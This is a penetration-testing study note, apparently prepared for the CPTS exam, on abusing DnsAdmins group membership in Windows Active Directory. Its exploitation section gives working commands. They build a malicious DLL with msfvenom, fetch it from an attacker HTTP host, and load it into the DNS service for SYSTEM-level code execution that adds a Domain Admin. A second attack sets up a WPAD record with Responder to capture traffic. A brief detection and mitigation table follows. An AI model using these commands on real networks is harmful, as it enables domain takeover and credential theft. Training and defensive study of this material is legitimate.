```markdown
---
tags:
  - cpts
  - penetration-testing
  - dnsadmin-privilege-escalation
date: "2023-11-09"
status: complete
difficulty: advanced
---

# DnsAdmins Group Privilege Escalation

> **🎯 Objective:** Leverage membership in the DnsAdmins group to escalate privileges on Domain Controllers or dedicated DNS servers.

---

## 📋 Overview

**DnsAdmins group** members have access to DNS information and can manipulate DNS service configuration. Since the Windows DNS service runs as NT AUTHORITY\SYSTEM, membership in this group can be leveraged for privilege escalation through custom DLL plugin injection.

**Key Concepts:**
- DnsAdmins Group
- Custom DLL Injection
- Privilege Escalation

---

## 🔍 Phase 1: Discovery & Enumeration

### Initial Reconnaissance
```bash
# Verify DnsAdmins membership
Get-ADGroupMember -Identity DnsAdmins
whoami /groups
```

### Service-Specific Enumeration
```bash
sc.exe sdshow DNS
dnscmd /info
```

---

## 💥 Phase 2: Vulnerability Identification

### Common Findings Matrix

| Finding | Impact | Severity |
|---|---|---|
| DnsAdmins group membership | Full control over DNS service configuration | High |
| Custom DLL injection via ServerLevelPluginDll registry key | SYSTEM-level code execution | Critical |

---

## ⚔️ Phase 3: Exploitation

### Attack Vector 1: Custom DLL Injection
```bash
# Generate malicious DLL (msfvenom)
msfvenom -p windows/x64/exec cmd='net group "domain admins" netadm /add /domain' -f dll -o adduser.dll

# Host DLL on HTTP server
python3 -m http.server 7777

# Download and configure DLL
wget "http://10.10.14.80:7777/adduser.dll" -outfile "adduser.dll"
dnscmd.exe /config /serverlevelplugindll C:\Users\netadm\adduser.dll

# Restart DNS service to trigger DLL loading
sc stop dns
sc start dns

#clean up!! critical
# Remove the malicious registry key so DNS can start normally
#the ip there is the domain controller internal ip take note
reg delete \\10.129.43.9\HKLM\SYSTEM\CurrentControlSet\Services\DNS\Parameters /v ServerLevelPluginDll

# Start the service again
sc.exe start dns
```

### Attack Vector 2: WPAD Manipulation
```bash
# Disable global query block list
Set-DnsServerGlobalQueryBlockList -Enable $false -ComputerName dc01.inlanefreight.local

# Create WPAD record pointing to attack machine
Add-DnsServerResourceRecordA -Name wpad -ZoneName inlanefreight.local -ComputerName dc01.inlanefreight.local -IPv4Address 10.10.14.3

# Set up Responder for traffic capture
responder -I eth0 -A
```

---

## 🧠 Phase 4: Post-Exploitation

### Privilege Escalation Paths
```bash
# Verify privilege escalation
net group "Domain Admins" /dom
```

### Persistence & Lateral Movement
```bash
# Add user to Domain Admins
net localgroup administrators netadm /add
```

---

## 🗺️ Exam Mental Model

```text
DnsAdmins Group -> Custom DLL Injection -> SYSTEM Privileges -> Privilege Escalation
```

> [!SUCCESS] DnsAdmins Rule of Thumb
> Always ensure full path specification for custom DLL injection.

---

## 🛡️ Defensive Perspective

| Attack | Detection | Mitigation |
|---|---|---|
| Custom DLL Injection | Monitor ServerLevelPluginDll registry key changes | Implement application whitelisting, restrict DNS service permissions |
| WPAD Manipulation | Detect unusual DNS queries to wpad records | Enable DNS audit logging, monitor for suspicious activities |

---

## 📚 Key Takeaways

> [!ABSTRACT] Must Remember
> 1. DnsAdmins group membership enables full control over DNS service configuration.
> 2. Custom DLL injection through ServerLevelPluginDll registry key can achieve SYSTEM-level code execution.
> 3. Full path specification is mandatory for successful exploitation.
> 4. WPAD manipulation can redirect traffic to an attacker-controlled server.

---

## 🔗 Related Topics

- [[DnsAdmins Group Privilege Escalation]]
- [[Custom DLL Injection]]
- [[WPAD Manipulation]]

---

## 🧪 Practice

- [ ] HTB Room: DnsAdmins
- [ ] CTF Challenge: DNS Exploit
- [ ] Reproduce exploit manually without tools
```